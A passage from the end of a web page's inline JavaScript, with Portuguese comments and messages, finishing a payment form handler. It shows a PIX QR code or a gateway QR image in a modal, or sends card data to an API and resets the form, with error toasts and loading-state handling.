            height: 200, 
            correctLevel: QRCode.CorrectLevel.M 
          });
        } else if (qrCode) {
          // Fallback: se não tiver copia-cola válido, tenta usar a imagem da gateway
          const img = document.createElement('img');
          img.src = qrCode;
          img.width = 180;
          img.height = 180;
          img.alt = 'QR Code PIX';
          qrEl.appendChild(img);
        }

        showPixModal();

      } else {
        await enviarCartaoParaAPI(dados);
        await new Promise(r => setTimeout(r, 1500));
        form.reset();
      }
    } catch (err) {
      console.error('Erro no submit:', err);
      mostrarToast('Erro de conexão. Tente novamente.', 'erro');
    } finally {
      setLoading(false);
    }
  });
})();
</script>
</body>
</html>
